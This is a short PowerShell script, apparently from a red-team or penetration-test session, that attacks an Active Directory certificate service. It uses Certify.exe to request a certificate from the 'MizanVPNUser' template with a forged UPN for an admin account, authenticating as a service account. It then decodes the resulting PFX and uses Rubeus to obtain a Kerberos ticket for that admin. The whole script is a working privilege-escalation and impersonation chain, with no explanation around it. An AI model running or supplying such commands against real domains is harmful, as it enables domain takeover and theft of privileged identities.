$ErrorActionPreference='Continue'
"=== REQ_PFX"
$o = & C:\Temp\Certify.exe request --ca ca01.corp.mizanchain.com\MizanChain-Root-CA --template MizanVPNUser --subject "CN=adm.r.cruz" --upn adm.r.cruz@corp.mizanchain.com --username corp.mizanchain.com\svc_settle --password "<svc_settle password>" --out-file C:\Temp\ad3.pfx.b64 --password <PFX file password> 2>&1 | Out-String
$o.Substring([Math]::Max(0,$o.Length-700))
"=== PFX"; if(Test-Path C:\Temp\ad3.pfx.b64){ "b64len " + (Get-Content C:\Temp\ad3.pfx.b64 -Raw).Trim().Length; [IO.File]::WriteAllBytes('C:\Temp\ad3.pfx',[Convert]::FromBase64String((Get-Content C:\Temp\ad3.pfx.b64 -Raw).Trim())); "pfx " + (Get-Item C:\Temp\ad3.pfx).Length }
"=== TGT"
$t = & C:\Temp\Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad3.pfx /password:<PFX file password> /domain:corp.mizanchain.com /dc:10.10.1.10 /outfile:C:\Temp\ad3.kirbi /nowrap 2>&1 | Out-String
$t.Substring([Math]::Max(0,$t.Length-1500))
"=== KIRBI"; if(Test-Path C:\Temp\ad3.kirbi){ (Get-Item C:\Temp\ad3.kirbi).Length }